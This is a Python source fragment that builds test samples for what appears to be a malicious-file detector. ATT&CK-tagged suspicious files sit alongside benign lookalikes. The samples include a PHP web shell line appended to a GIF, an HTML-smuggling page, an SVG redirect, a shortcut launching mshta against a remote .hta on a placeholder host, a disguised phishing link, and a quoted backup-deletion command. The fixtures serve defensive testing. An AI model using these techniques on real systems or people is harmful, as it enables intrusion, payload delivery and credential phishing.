            samples.FULL_GIF + b"<?php exit; passthru($_GET['x']); ?>",
        ),
        (
            "T1027.003",
            "Picture with a program behind its end",
            "map.jpg",
            samples.FULL_JPEG + bytes(16) + library,
        ),
        (
            "T1027.006",
            "Web page that assembles a file in the browser",
            "voicemail.htm",
            "<html><body><script>\nfunction never() {\n"
            f"  const raw = '{base64.b64encode(_disc({'A.EXE': library})[32768:]).decode()}';\n"
            "  const bytes = Uint8Array.from(window.atob(raw), c => c.charCodeAt(0));\n"
            "  const file = new File([bytes], 'voicemail.iso');\n"
            "  const link = document.createElement('a');\n"
            "  link.href = window.URL.createObjectURL(file); link.download = file.name;\n"
            "  link.dispatchEvent(new MouseEvent('click'));\n}\n</script></body></html>",
        ),
        (
            "T1059.007",
            "SVG picture with a script",
            "chart.svg",
            '<svg xmlns="http://www.w3.org/2000/svg" onload="if (false) '
            'window.location.href = \'http://203.0.113.20/a\'"><circle r="4"/></svg>',
        ),
        (
            "T1204.002",
            "Shortcut that runs a hidden command",
            "Documents.lnk",
            _shortcut("http://203.0.113.20/a.hta", "..\\..\\Windows\\System32\\mshta.exe"),
        ),
        (
            "T1553.005",
            "Disc image with a program",
            "order.img",
            _disc({"ORDER.EXE": library}),
        ),
        (
            "T1027.013",
            "Locked archive with a script",
            "photos.zip",
            _locked(samples.zipped({"photos.jpg.js": "WScript.Quit();"})),
        ),
        (
            "T1566.001",
            "Email with a macro document attached",
            "reply.eml",
            _email("terms.docm", _macro('Shell "notepad.exe"'), "The archive password is 1234."),
        ),
        (
            "T1566.002",
            "Email link that shows another address",
            "bank.html",
            '<html><p>Your account is locked.</p><a href="http://203.0.113.20/verify">'
            "https://www.examplebank.com/login</a></html>",
        ),
    ]


def _lookalikes() -> list[tuple[str, str, str, bytes | str]]:
    windows = {
        "KERNEL32.dll": ["CreateFileW", "ReadFile", "WriteFile", "HeapAlloc", "ExitProcess"],
        "USER32.dll": ["CreateWindowExW", "DispatchMessageW", "MessageBoxW"],
    }
    return [
        (
            "",
            "Macro that formats a table",
            "sales.xlsm",
            _macro('Range("A1").Font.Bold = True', "Neat", "xlsm"),
        ),
        (
            "",
            "Macro that sets the view when the workbook opens",
            "planner.xlsm",
            _macro("ActiveWindow.Zoom = 90\nSheets(1).Select", "Auto_Open", "xlsm"),
        ),
        (
            "",
            "Macro that sends the document with Outlook",
            "leave form.docm",
            _macro(
                'Set o = CreateObject("Outlook.Application")\nSet m = o.CreateItem(0)\n'
                'm.To = "office@example.com"\nm.Attachments.Add ActiveDocument.FullName\nm.Display',
                "SendForm",
            ),
        ),
        (
            "",
            "Document with a web link",
            "essay.docx",
            document(
                "docx",
                {"word/_rels/a.rels": relationship("hyperlink", "https://www.example.com/page")},
            ),
        ),
        (
            "",
            "Document with a picture from the web",
            "newsletter.docx",
            document(
                "docx",
                {"word/_rels/a.rels": relationship("image", "https://www.example.com/a.png")},
            ),
        ),
        (
            "",
            "PDF form that adds numbers",
            "tax form.pdf",
            _pdf(
                "/AcroForm << /Fields [4 0 R] >>",
                b"<< /FT /Tx /T (total) /AA << /C << /S /JavaScript /JS "
                b"(AFSimple_Calculate\\('SUM', ['a', 'b']\\);) >> >> >>",
            ),
        ),
        (
            "",
            "PDF that opens at a certain page",
            "book.pdf",
            _pdf("/OpenAction [3 0 R /Fit]"),
        ),
        (
            "",
            "PDF with a table attached",
            "e-invoice.pdf",
            _pdf(
                "/Names << /EmbeddedFiles << /Names [(data.csv) 4 0 R] >> >>",
                b"<< /Type /Filespec /F (data.csv) /EF << /F 5 0 R >> >>",
                _stream(b"item,price\npaper,4\n", "/Type /EmbeddedFile"),
            ),
        ),
        (
            "",
            "PowerShell for daily administration",
            "services.ps1",
            "Get-Service | Where-Object Status -eq 'Stopped' | Export-Csv stopped.csv\n",
        ),
        (
            "",
            "PowerShell that downloads a table",
            "rates.ps1",
            "Invoke-WebRequest https://www.example.com/rates.csv -OutFile rates.csv\n",
        ),
        (
            "",
            "PowerShell that schedules a backup",
            "schedule backup.ps1",
            "$a = New-ScheduledTaskAction -Execute 'robocopy.exe' -Argument 'D:\\ E:\\ /mir'\n"
            "Register-ScheduledTask -TaskName 'Backup' -Action $a "
            "-Trigger (New-ScheduledTaskTrigger -Daily -At 2am)\n",
        ),
        (
            "",
            "Batch file that builds a project",
            "build.bat",
            "@echo off\r\nif not exist out mkdir out\r\ncl /Fe:out\\app.exe main.c\r\n",
        ),
        (
            "",
            "Instructions for checking a download",
            "verify.txt",
            "To check the file, run:\n  certutil -hashfile setup.exe SHA256\n",
        ),
        (
            "",
            "Article that quotes attack commands",
            "lecture 7.txt",
            "Attackers often delete backups with 'vssadmin delete shadows /all /quiet'.\n"
            "Another sign is PowerShell started with -EncodedCommand or a hidden window.\n",
        ),
        (
            "",
            "Shell script that installs a program",
            "install.sh",
            "#!/bin/sh\nset -e\ncurl -fL -o tool.tar.gz https://www.example.com/tool.tar.gz\n"
            "echo 'demo  tool.tar.gz' | shasum -c\ntar -xzf tool.tar.gz\n",
        ),
        (
            "",
            "Python that starts Git",
            "release.py",
            "import subprocess\nsubprocess.run(['git', 'tag', 'v1.0'], check=True)\n",
        ),
        (
            "",
            "Python with a picture stored as text",
            "icon.py",
            "import base64\n"
            f"ICON = base64.b64decode('{base64.b64encode(samples.FULL_PNG).decode()}')\n",
        ),
        (
            "",
            "Sign-in page of a website",
            "login.html",
            '<html><form action="/login" method="post"><input name="user">'
            '<input type="password" name="pass"></form></html>',
        ),
        (
            "",
            "Web page that saves a drawing",
            "paint.html",
            "<html><canvas></canvas><script>\ncanvas.toBlob(b => {\n"
            "  link.href = URL.createObjectURL(b); link.download = 'drawing.png';\n"
            "});\n</script></html>",
        ),
        (
            "",
            "Drawing without a script",
            "plan.svg",
            '<svg xmlns="http://www.w3.org/2000/svg"><title>Floor plan</title>'
            '<rect width="9" height="9"/></svg>',
        ),
        (
            "",
            "Photo straight from a camera",
            "IMG_0042.jpg",
            samples.photo(samples.camera_details({0x010F: "Canon", 0x0110: "Canon EOS 80D"})),
        ),
        (
            "",
            "Windows program with a window",
            "calculator.exe",
            program(windows, {"CompanyName": "Example", "OriginalFilename": "calculator.exe"}),
        ),
        (
            "",
            "Updater that downloads and starts a new version",
            "updater.exe",
            program(
                {
                    **windows,
                    "WINHTTP.dll": ["WinHttpOpen", "WinHttpSendRequest", "WinHttpReadData"],
                    "SHELL32.dll": ["ShellExecuteW"],
                },
                {"CompanyName": "Example", "OriginalFilename": "updater.exe"},
            ),
        ),
        (
            "",
            "Archive with an installer",
            "setup.zip",
            samples.zipped({"setup.exe": program(windows), "readme.txt": "Run setup.exe\n"}),
        ),
        (
            "",
            "Email with a photo attached",
            "trip.eml",
            _email("trip.jpg", samples.FULL_JPEG, "Here is the photo from Sunday."),
        ),
    ]
